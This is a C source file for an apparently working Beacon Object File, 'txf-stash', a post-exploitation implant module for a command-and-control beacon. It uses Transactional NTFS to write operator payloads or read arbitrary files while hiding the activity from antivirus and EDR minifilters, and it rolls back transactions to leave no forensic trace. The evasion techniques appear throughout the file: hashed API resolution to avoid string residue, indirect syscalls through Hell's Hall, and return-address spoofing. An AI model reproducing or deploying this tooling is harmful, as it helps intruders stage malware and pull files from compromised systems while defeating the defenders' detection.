/*
 * txf-stash -- TxF (Transactional NTFS) based covert data staging.
 *
 * Novel primitive chain:
 *
 *   KTM (Kernel Transaction Manager) transactions require no special
 *   privileges -- standard users can call NtCreateTransaction freely.
 *   Data written via a transacted file handle is invisible to
 *   non-transacted observers (including non-enlisted minifilter
 *   instances such as WdFilter).  FltMgr does not propagate
 *   transacted I/O state to minifilter instances that are not
 *   enlisted in the transaction.  NtRollbackTransaction eliminates
 *   all disk evidence atomically.  NtCommitTransaction materializes
 *   all transacted writes in a single atomic operation.
 *
 *   Three operational modes:
 *
 *   stash  (mode 0): Atomic file write.  Data is written within a
 *          transaction and committed in one operation.  During the
 *          write phase, non-transacted minifilters cannot observe
 *          the data.  After commit, the file appears atomically.
 *
 *   ghost  (mode 1): Zero-artifact staging buffer.  Data is written
 *          to a transacted ghost file, read back through the same
 *          transacted handle (output via BeaconOutput), then the
 *          transaction is rolled back.  The file never materializes
 *          on disk.  Zero forensic artifact.
 *
 *   retrieve (mode 2): Isolated file read.  An existing file is
 *          opened within a transaction for reading.  TxF enforces
 *          ERROR_SHARING_VIOLATION on concurrent non-transacted
 *          writers, providing exclusive read isolation.  Contents
 *          are output via BeaconOutput, then the transaction is
 *          rolled back.
 *
 * All module/export resolution via PEB walk + DJB2 hash (zero string
 * residue for NT APIs).  NT syscalls dispatched via Hell's Hall +
 * indirect gadget + return-address spoofing.
 *
 * Args (operator):
 *   1. short:    mode (0=stash, 1=ghost, 2=retrieve)
 *   2. z-string: file path (absolute DOS path)
 *   3. b-binary: payload data (stash/ghost mode only)
 *
 * x64 only.
 */

#include <windows.h>

#ifdef TEST
#  undef DECLSPEC_IMPORT
#  define DECLSPEC_IMPORT
#endif

#include "beacon.h"

#ifndef _NTSTATUS_DEFINED
typedef LONG NTSTATUS;
#define _NTSTATUS_DEFINED
#endif

#define NT_SUCCESS(s) ((NTSTATUS)(s) >= 0)

/* ======================================================================
 * Infrastructure headers (order matters: resolve -> spoof -> syscall)
 * ====================================================================== */

#include "resolve.h"
#include "spoof.h"
#include "syscall.h"

/* ======================================================================
 * DJB2 hash constants
 * ====================================================================== */

/* ntdll NT syscall stubs */
#define H_NtCommitTransaction           0xe2b88016u
#define H_NtRollbackTransaction         0x5fbc6737u
#define H_NtWriteFile                   0xd69326b2u
#define H_NtReadFile                    0x2e979ae3u
#define H_NtQueryInformationFile        0x4725f863u
/* NtClose already defined in resolve.h: 0x8b8e133du */

/* ntdll user-mode helpers */
#define H_RtlAllocateHeap               0xc0b381dau
#define H_RtlFreeHeap                   0x70ba71d7u

/* kernel32 / kernelbase */
#define H_GetProcessHeap                0xc6580d02u
#define H_CreateFileTransactedW         0x4b0ee579u

/* ======================================================================
 * NT structure definitions (avoid SDK dependency)
 * ====================================================================== */

typedef struct _IO_STATUS_BLOCK_L {
    union {
        NTSTATUS Status;
        PVOID    Pointer;
    };
    ULONG_PTR Information;
} IO_STATUS_BLOCK_L, *PIO_STATUS_BLOCK_L;

typedef struct _FILE_STANDARD_INFORMATION_L {
    LARGE_INTEGER AllocationSize;
    LARGE_INTEGER EndOfFile;
    ULONG         NumberOfLinks;
    BOOLEAN       DeletePending;
    BOOLEAN       Directory;
} FILE_STANDARD_INFORMATION_L;

/* Constants */
#define FILE_ATTRIBUTE_NORMAL_L     0x00000080u
#define FILE_SHARE_READ_L           0x00000001u

#ifndef STATUS_END_OF_FILE
#define STATUS_END_OF_FILE          ((NTSTATUS)0xC0000011L)
#endif

/* FileStandardInformation class */
#define FileStandardInformation_L   5

/* ======================================================================
 * Function pointer typedefs for non-syscall APIs
 *
 * CreateFileTransactedW takes the transaction handle as a direct
 * parameter (arg 8), avoiding TEB manipulation entirely.  This is
 * resolved from kernel32 via DJB2 hash.  The internal NtCreateFile
 * call goes through the standard ntdll stub path.
 * ====================================================================== */

typedef HANDLE (WINAPI *FN_CreateFileTransactedW)(
    LPCWSTR lpFileName, DWORD dwDesiredAccess, DWORD dwShareMode,
    LPSECURITY_ATTRIBUTES lpSecurityAttributes, DWORD dwCreationDisposition,
    DWORD dwFlagsAndAttributes, HANDLE hTemplateFile,
    HANDLE hTransaction, PUSHORT pusMiniVersion, PVOID lpExtendedParameter);
typedef HANDLE  (WINAPI *FN_GetProcessHeap)(void);
typedef LPVOID  (NTAPI  *FN_RtlAllocateHeap)(HANDLE, ULONG, SIZE_T);
typedef BOOLEAN (NTAPI  *FN_RtlFreeHeap)(HANDLE, ULONG, LPVOID);

/* ======================================================================
 * Resolved API table (populated at init)
 * ====================================================================== */

static struct {
    FN_CreateFileTransactedW    pCreateFileTx;
    FN_GetProcessHeap           pGetProcessHeap;
    FN_RtlAllocateHeap          pRtlAllocateHeap;
    FN_RtlFreeHeap              pRtlFreeHeap;
} g_api;

/* cli4bofs EAX zeroing -- volatile prevents dead-store elimination. */
static volatile int g_init = 1;

/* ======================================================================
 * Syscall entry indices
 * ====================================================================== */

enum {
    SCI_COMMIT_TX = 0,
    SCI_ROLLBACK_TX,
    SCI_WRITE_FILE,
    SCI_READ_FILE,
    SCI_QUERY_INFO,
    SCI_CLOSE,
    SCI_COUNT
};

/* ======================================================================
 * Helpers
 * ====================================================================== */

/* Byte-by-byte zero. */
static void bof_zero(volatile BYTE *dst, SIZE_T n)
{
    SIZE_T i;
    for (i = 0; i < n; i++) dst[i] = 0;
}

/*
 * Build wide-char path from ASCII DOS path.
 * Input:  "C:\path\to\file"
 * Output: L"C:\path\to\file"
 *
 * Returns wide-char count (excluding NUL), or 0 on failure.
 */
static int build_wide_path(const char *path, int pathLen,
                           wchar_t *buf, int bufMax)
{
    int i, pos = 0;

    if (bufMax < 4 || pathLen < 2) return 0;

    for (i = 0; i < pathLen && path[i] && pos < bufMax - 1; i++)
        buf[pos++] = (wchar_t)(unsigned char)path[i];

    buf[pos] = L'\0';
    return pos;
}

/* ======================================================================
 * resolve_apis -- resolve all non-syscall APIs via PEB walk.
 * Returns 1 on success, 0 on failure.
 * ====================================================================== */

static int resolve_apis(PVOID ntdll, PVOID k32base, PVOID kbBase)
{
    g_api.pCreateFileTx = (FN_CreateFileTransactedW)
        resolve_export(k32base, H_CreateFileTransactedW);

    g_api.pRtlAllocateHeap = (FN_RtlAllocateHeap)
        resolve_export(ntdll, H_RtlAllocateHeap);
    g_api.pRtlFreeHeap = (FN_RtlFreeHeap)
        resolve_export(ntdll, H_RtlFreeHeap);

    if (kbBase)
        g_api.pGetProcessHeap = (FN_GetProcessHeap)
            resolve_export(kbBase, H_GetProcessHeap);
    if (!g_api.pGetProcessHeap)
        g_api.pGetProcessHeap = (FN_GetProcessHeap)
            resolve_export(k32base, H_GetProcessHeap);

    if (!g_api.pCreateFileTx || !g_api.pRtlAllocateHeap ||
        !g_api.pRtlFreeHeap || !g_api.pGetProcessHeap)
        return 0;

    return 1;
}

/* ======================================================================
 * Heap helpers (via resolved APIs)
 * ====================================================================== */

static PVOID heap_alloc(SIZE_T size)
{
    return g_api.pRtlAllocateHeap(g_api.pGetProcessHeap(), 0, size);
}

static void heap_free(PVOID ptr)
{
    if (ptr) g_api.pRtlFreeHeap(g_api.pGetProcessHeap(), 0, ptr);
}

/* ======================================================================
 * create_transaction -- NtCreateTransaction wrapper.
 * Returns transaction HANDLE or NULL on failure.
 * ====================================================================== */

/*
 * Typedef for ktmw32.dll!CreateTransaction -- used as the primary
 * transaction creation path.  ktmw32.dll is a lightweight wrapper
 * around NtCreateTransaction that sets correct defaults for the
 * TxF resource manager enlistment.
 */
typedef HANDLE (WINAPI *FN_CreateTransaction)(
    LPSECURITY_ATTRIBUTES lpTransactionAttributes,
    LPGUID UOW, DWORD CreateOptions, DWORD IsolationLevel,
    DWORD IsolationFlags, DWORD Timeout, LPWSTR Description);

#define H_KTMW32_DLL                    0x89707077u
#define H_CreateTransaction             0x3003a3ffu
#define H_LoadLibraryW                  0x5fbff111u
#define H_FreeLibrary                   0x30eece3cu

typedef HMODULE (WINAPI *FN_LoadLibraryW)(LPCWSTR);
typedef BOOL    (WINAPI *FN_FreeLibrary)(HMODULE);

static FN_FreeLibrary   g_pFreeLib = NULL;
static HMODULE          g_hKtm    = NULL;

static HANDLE create_transaction(SC_ENTRY sc[], PVOID k32base)
{
    FN_LoadLibraryW    pLoad;
    FN_CreateTransaction pCreateTx;
    HANDLE hTx;

    /* Stack-construct L"ktmw32.dll" */
    wchar_t dllName[12];
    dllName[0]  = L'k';  dllName[1]  = L't';  dllName[2]  = L'm';
    dllName[3]  = L'w';  dllName[4]  = L'3';  dllName[5]  = L'2';
    dllName[6]  = L'.';  dllName[7]  = L'd';  dllName[8]  = L'l';
    dllName[9]  = L'l';  dllName[10] = L'\0';

    pLoad = (FN_LoadLibraryW)resolve_export(k32base, H_LoadLibraryW);
    if (!pLoad) return NULL;
    g_pFreeLib = (FN_FreeLibrary)resolve_export(k32base, H_FreeLibrary);

    g_hKtm = pLoad(dllName);
    if (!g_hKtm) return NULL;

    pCreateTx = (FN_CreateTransaction)resolve_export((PVOID)g_hKtm, H_CreateTransaction);
    if (!pCreateTx) return NULL;

    hTx = pCreateTx(NULL, NULL, 0, 0, 0, 0, NULL);
    if (hTx == INVALID_HANDLE_VALUE) return NULL;

    (void)sc; /* sc reserved for NtCommit/NtRollback/NtClose */
    return hTx;
}

/* ======================================================================
 * txf_create_file -- CreateFileTransactedW wrapper.
 *
 * Uses the Win32 CreateFileTransactedW API (resolved from kernel32
 * via DJB2 hash) which accepts the transaction handle directly as
 * parameter 8.  This avoids TEB manipulation entirely.
 *
 * dosPath: wide-char DOS path (e.g., L"C:\path\file.tmp")
 * access: GENERIC_READ / GENERIC_WRITE
 * disposition: CREATE_ALWAYS (2) / CREATE_NEW (1) / OPEN_EXISTING (3)
 * hTx: transaction handle from NtCreateTransaction
 * Returns file HANDLE or INVALID_HANDLE_VALUE on failure.
 * ====================================================================== */

static HANDLE txf_create_file(wchar_t *dosPath, DWORD access,
                              DWORD disposition, HANDLE hTx)
{
    HANDLE h = g_api.pCreateFileTx(
        dosPath,
        access,
        FILE_SHARE_READ_L,         /* share read */
        NULL,                       /* security   */
        disposition,
        FILE_ATTRIBUTE_NORMAL_L,
        NULL,                       /* template   */
        hTx,                        /* transaction */
        NULL,                       /* mini version */
        NULL);                      /* extended     */
#ifdef VERBOSE
    if (h == INVALID_HANDLE_VALUE) {
        /* Read TEB.LastErrorValue directly (offset 0x68 on x64) */
        DWORD lastErr = *(DWORD *)((BYTE *)(ULONG_PTR)__readgsqword(0x30) + 0x68);
        BeaconPrintf(CALLBACK_ERROR, "cft: %u d=%u a=0x%x", lastErr, disposition, access);
    }
#endif
    return h;
}

/* ======================================================================
 * write_file -- NtWriteFile wrapper, writes data in chunks.
 * Returns total bytes written, or -1 on failure.
 * ====================================================================== */

#define WRITE_CHUNK (64 * 1024)

static int write_file(SC_ENTRY sc[], HANDLE hFile,
                      const char *data, int dataLen)
{
    int               offset = 0;
    NTSTATUS          st;
    IO_STATUS_BLOCK_L iosb;
    LARGE_INTEGER     byteOff;

    while (offset < dataLen) {
        int chunk = dataLen - offset;
        if (chunk > WRITE_CHUNK) chunk = WRITE_CHUNK;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        byteOff.QuadPart = (LONGLONG)offset;

        st = ISYSCALL9(&sc[SCI_WRITE_FILE],
            hFile,              /* FileHandle    */
            NULL,               /* Event         */
            NULL,               /* ApcRoutine    */
            NULL,               /* ApcContext    */
            &iosb,              /* IoStatusBlock */
            (PVOID)(data + offset), /* Buffer    */
            (ULONG)chunk,       /* Length         */
            &byteOff,           /* ByteOffset    */
            NULL);              /* Key           */

        if (!NT_SUCCESS(st)) return -1;
        offset += (int)iosb.Information;
    }

    return offset;
}

/* ======================================================================
 * read_file_contents -- read entire file via NtReadFile + NtQueryInfo.
 * Allocates output buffer on heap.  Caller must heap_free().
 * Returns bytes read, or -1 on failure.  *outBuf set to allocated buffer.
 * ====================================================================== */

#define READ_CHUNK (64 * 1024)
#define MAX_READ_SIZE (16 * 1024 * 1024)

static int read_file_contents(SC_ENTRY sc[], HANDLE hFile,
                              char **outBuf)
{
    NTSTATUS                   st;
    IO_STATUS_BLOCK_L          iosb;
    FILE_STANDARD_INFORMATION_L fsi;
    LARGE_INTEGER              fileSize;
    LARGE_INTEGER              byteOff;
    char                      *buf;
    int                        total = 0;

    *outBuf = NULL;

    /* Query file size. */
    bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
    bof_zero((volatile BYTE *)&fsi, sizeof(fsi));

    st = ISYSCALL5(&sc[SCI_QUERY_INFO],
        hFile,
        &iosb,
        &fsi,
        (ULONG)sizeof(fsi),
        FileStandardInformation_L);

    if (!NT_SUCCESS(st)) return -1;

    fileSize = fsi.EndOfFile;
    if (fileSize.QuadPart <= 0) return 0;
    if (fileSize.QuadPart > MAX_READ_SIZE) return -1;

    buf = (char *)heap_alloc((SIZE_T)fileSize.QuadPart);
    if (!buf) return -1;

    /* Read in chunks. */
    while (total < (int)fileSize.QuadPart) {
        int chunk = (int)fileSize.QuadPart - total;
        if (chunk > READ_CHUNK) chunk = READ_CHUNK;

        bof_zero((volatile BYTE *)&iosb, sizeof(iosb));
        byteOff.QuadPart = (LONGLONG)total;

        st = ISYSCALL9(&sc[SCI_READ_FILE],
            hFile,
            NULL,
            NULL,
            NULL,
            &iosb,
            buf + total,
            (ULONG)chunk,
            &byteOff,
            NULL);

        if (st == STATUS_END_OF_FILE) break;
        if (!NT_SUCCESS(st)) {
            heap_free(buf);
            return -1;
        }
        if (iosb.Information == 0) break;
        total += (int)iosb.Information;
    }

    *outBuf = buf;
    return total;
}

/* ======================================================================
 * STASH (mode 0): Atomic file write via TxF commit.
 *
 * 1. NtCreateTransaction
 * 2. RtlSetCurrentTransaction(hTx)
 * 3. NtCreateFile (FILE_OVERWRITE_IF) within transaction
 * 4. NtWriteFile (chunked)
 * 5. NtClose(hFile)
 * 6. RtlSetCurrentTransaction(NULL)
 * 7. NtCommitTransaction -> file appears atomically
 * 8. NtClose(hTx)
 *
 * During the write phase, non-transacted minifilter instances
 * (including WdFilter) cannot observe the data being written.
 * After commit, the file materializes in a single atomic operation.
 * ====================================================================== */

static int do_stash(SC_ENTRY sc[], const char *data, int dataLen,
                    wchar_t *wPath, HANDLE hTx)
{
    HANDLE   hFile = NULL;
    NTSTATUS st;
    int      written;

    /* 1. Create file within transaction via CreateFileTransactedW. */
    hFile = txf_create_file(wPath, 0xC0000000u, /* GENERIC_READ|GENERIC_WRITE */
                            2, /* CREATE_ALWAYS */
                            hTx);
    if (hFile == INVALID_HANDLE_VALUE || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, "e2: file");
        return 0;
    }

    /* 2. Write data via NtWriteFile (indirect syscall). */
    written = write_file(sc, hFile, data, dataLen);
    if (written < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: write");
        ISYSCALL1(&sc[SCI_CLOSE], hFile);
        return 0;
    }

    /* 3. Close file. */
    ISYSCALL1(&sc[SCI_CLOSE], hFile);

    /* 4. Commit -- file materializes atomically. */
    st = ISYSCALL2(&sc[SCI_COMMIT_TX], hTx, (ULONG_PTR)1);
    if (!NT_SUCCESS(st)) {
        BeaconPrintf(CALLBACK_ERROR, "e4: commit 0x%08x", (unsigned int)st);
        return 0;
    }

    BeaconPrintf(CALLBACK_OUTPUT, "S %d", written);
    return 1;
}

/* ======================================================================
 * GHOST (mode 1): Zero-artifact staging buffer.
 *
 * 1. NtCreateTransaction
 * 2. RtlSetCurrentTransaction(hTx)
 * 3. NtCreateFile (FILE_CREATE) -- ghost file, never committed
 * 4. NtWriteFile
 * 5. NtReadFile -- read back through transacted handle
 * 6. NtClose(hFile)
 * 7. RtlSetCurrentTransaction(NULL)
 * 8. NtRollbackTransaction -> file never existed on disk
 * 9. NtClose(hTx)
 * 10. BeaconOutput -- return staged data to operator
 *
 * The file exists only within the transaction's isolated view.
 * Non-transacted observers (including EDR minifilters) never see it.
 * After rollback, zero forensic artifact remains on disk.
 * ====================================================================== */

static int do_ghost(SC_ENTRY sc[], const char *data, int dataLen,
                    wchar_t *wPath, HANDLE hTx)
{
    HANDLE   hFile = NULL;
    char    *readBuf = NULL;
    int      bytesRead;

    /* 1. Create ghost file via CreateFileTransactedW. */
    hFile = txf_create_file(wPath, 0xC0000000u, /* GENERIC_READ|GENERIC_WRITE */
                            2, /* CREATE_ALWAYS */
                            hTx);
    if (hFile == INVALID_HANDLE_VALUE || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, "e2: ghost");
        return 0;
    }

    /* 2. Write data to ghost file via NtWriteFile (indirect syscall). */
    if (write_file(sc, hFile, data, dataLen) < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: write");
        ISYSCALL1(&sc[SCI_CLOSE], hFile);
        return 0;
    }

    /* 3. Read back through same transacted handle. */
    bytesRead = read_file_contents(sc, hFile, &readBuf);
    if (bytesRead < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e4: read");
        ISYSCALL1(&sc[SCI_CLOSE], hFile);
        return 0;
    }

    /* 4. Close file. */
    ISYSCALL1(&sc[SCI_CLOSE], hFile);

    /* 5. Rollback -- ghost file vanishes, zero disk artifact. */
    ISYSCALL2(&sc[SCI_ROLLBACK_TX], hTx, (ULONG_PTR)1);

    /* 6. Output staged data. */
    if (bytesRead > 0 && readBuf)
        BeaconOutput(CALLBACK_OUTPUT, readBuf, bytesRead);

    heap_free(readBuf);

    BeaconPrintf(CALLBACK_OUTPUT, "G %d", bytesRead);
    return 1;
}

/* ======================================================================
 * RETRIEVE (mode 2): Isolated file read via TxF.
 *
 * 1. NtCreateTransaction
 * 2. RtlSetCurrentTransaction(hTx)
 * 3. NtCreateFile (FILE_OPEN) within transaction -- read isolation
 * 4. NtQueryInformationFile -> file size
 * 5. NtReadFile -> contents
 * 6. NtClose(hFile)
 * 7. RtlSetCurrentTransaction(NULL)
 * 8. NtRollbackTransaction -- clean up (read-only, no changes to roll back)
 * 9. NtClose(hTx)
 * 10. BeaconOutput -- return file contents
 *
 * TxF enforces ERROR_SHARING_VIOLATION on concurrent non-transacted
 * writers while the transacted read handle is open.
 * ====================================================================== */

static int do_retrieve(SC_ENTRY sc[], wchar_t *wPath, HANDLE hTx)
{
    HANDLE   hFile = NULL;
    char    *readBuf = NULL;
    int      bytesRead;

    /* 1. Open existing file via CreateFileTransactedW (read isolation). */
    hFile = txf_create_file(wPath, 0x80000000u, /* GENERIC_READ */
                            3, /* OPEN_EXISTING */
                            hTx);
    if (hFile == INVALID_HANDLE_VALUE || !hFile) {
        BeaconPrintf(CALLBACK_ERROR, "e2: open");
        return 0;
    }

    /* 2. Query size + read contents via NtReadFile (indirect syscall). */
    bytesRead = read_file_contents(sc, hFile, &readBuf);
    if (bytesRead < 0) {
        BeaconPrintf(CALLBACK_ERROR, "e3: read");
        ISYSCALL1(&sc[SCI_CLOSE], hFile);
        return 0;
    }

    /* 3. Close file. */
    ISYSCALL1(&sc[SCI_CLOSE], hFile);

    /* 4. Rollback (no changes to undo, just cleanup). */
    ISYSCALL2(&sc[SCI_ROLLBACK_TX], hTx, (ULONG_PTR)1);

    /* 5. Output file contents. */
    if (bytesRead > 0 && readBuf)
        BeaconOutput(CALLBACK_OUTPUT, readBuf, bytesRead);

    heap_free(readBuf);

    BeaconPrintf(CALLBACK_OUTPUT, "R %d", bytesRead);
    return 1;
}

/* ======================================================================
 * go() -- BOF entry point
 * ====================================================================== */

void go(char *args, int len)
{
#ifndef _WIN64
    (void)args; (void)len;
    BeaconPrintf(CALLBACK_ERROR, "x64 only");
    g_init = 0;
    return;
#else
    datap    parser;
    short    mode;          /* 0=stash, 1=ghost, 2=retrieve            */
    char    *path    = NULL;
    int      pathLen = 0;
    char    *data    = NULL;
    int      dataLen = 0;

    PVOID    ntdll   = NULL;
    PVOID    k32base = NULL;
    PVOID    kbBase  = NULL;

    SC_ENTRY sc[SCI_COUNT];
    HANDLE   hTx = NULL;
    int      i;
    int      ok = 0;

    wchar_t  wPath[520];
    int      wPathChars;

    static const DWORD sc_hashes[SCI_COUNT] = {
        H_NtCommitTransaction,
        H_NtRollbackTransaction,
        H_NtWriteFile,
        H_NtReadFile,
        H_NtQueryInformationFile,
        H_NtClose
    };

    /* ---- Null-args guard: COFFLoader passes go(NULL, 0) ------------ */
    if (!args || len < 7) {
        BeaconPrintf(CALLBACK_ERROR, "no args");
        g_init = 0; return;
    }

    /* ---- Parse args ------------------------------------------------ */
    BeaconDataParse(&parser, args, len);
    mode = BeaconDataShort(&parser);
    path = BeaconDataExtract(&parser, &pathLen);

    if (!path || pathLen <= 1) {
        BeaconPrintf(CALLBACK_ERROR, "no path");
        g_init = 0; return;
    }

    if (mode == 0 || mode == 1) {
        data = BeaconDataExtract(&parser, &dataLen);
        if (!data || dataLen <= 0) {
            BeaconPrintf(CALLBACK_ERROR, "no data");
            g_init = 0; return;
        }
    }

    /* ---- Module resolution (PEB walk) ------------------------------ */
    ntdll   = resolve_module(H_NTDLL_DLL);
    k32base = resolve_module(H_KERNEL32_DLL);
    kbBase  = resolve_module(H_KERNELBASE_DLL);
    if (!ntdll || !k32base) {
        BeaconPrintf(CALLBACK_ERROR, "module resolve");
        g_init = 0; return;
    }

    /* ---- Resolve NT syscalls via Hell's Hall ----------------------- */
    for (i = 0; i < SCI_COUNT; i++) {
        if (!sc_resolve(ntdll, sc_hashes[i], &sc[i])) {
            BeaconPrintf(CALLBACK_ERROR, "sc resolve %d", i);
            g_init = 0; return;
        }
    }

    /* ---- Syscall gadget + spoof init ------------------------------- */
    if (!sc_init_gadget(ntdll)) {
        BeaconPrintf(CALLBACK_ERROR, "gadget");
        g_init = 0; return;
    }
    init_spoof(sc[SCI_CLOSE].fn_addr);

    /* ---- Resolve non-syscall APIs ---------------------------------- */
    if (!resolve_apis(ntdll, k32base, kbBase)) {
        BeaconPrintf(CALLBACK_ERROR, "api resolve");
        g_init = 0; return;
    }

    /* ---- Build wide path from DOS path ----------------------------- */
    wPathChars = build_wide_path(path, pathLen, wPath, 520);
    if (wPathChars <= 0) {
        BeaconPrintf(CALLBACK_ERROR, "path");
        g_init = 0; return;
    }

    /* ---- Create KTM transaction ------------------------------------ */
    hTx = create_transaction(sc, k32base);
    if (!hTx) {
        BeaconPrintf(CALLBACK_ERROR, "e1: tx");
        g_init = 0; return;
    }

    /* ---- Dispatch by mode ------------------------------------------ */
    switch (mode) {
    case 0:  /* stash -- atomic commit write */
        ok = do_stash(sc, data, dataLen, wPath, hTx);
        break;

    case 1:  /* ghost -- zero-artifact staging */
        ok = do_ghost(sc, data, dataLen, wPath, hTx);
        break;

    case 2:  /* retrieve -- isolated read */
        ok = do_retrieve(sc, wPath, hTx);
        break;

    default:
        BeaconPrintf(CALLBACK_ERROR, "mode: 0/1/2");
        break;
    }

    /* ---- Cleanup: rollback on failure, always close tx ------------- */
    if (!ok && hTx)
        ISYSCALL2(&sc[SCI_ROLLBACK_TX], hTx, (ULONG_PTR)1);
    if (hTx)
        ISYSCALL1(&sc[SCI_CLOSE], hTx);

    /* Unload ktmw32.dll -- minimal footprint. */
    if (g_hKtm && g_pFreeLib)
        g_pFreeLib(g_hKtm);
    g_hKtm = NULL;
    g_pFreeLib = NULL;

    bof_zero((volatile BYTE *)&g_api, sizeof(g_api));
    bof_zero((volatile BYTE *)sc, sizeof(sc));

    g_init = 0;
#endif /* _WIN64 */
}
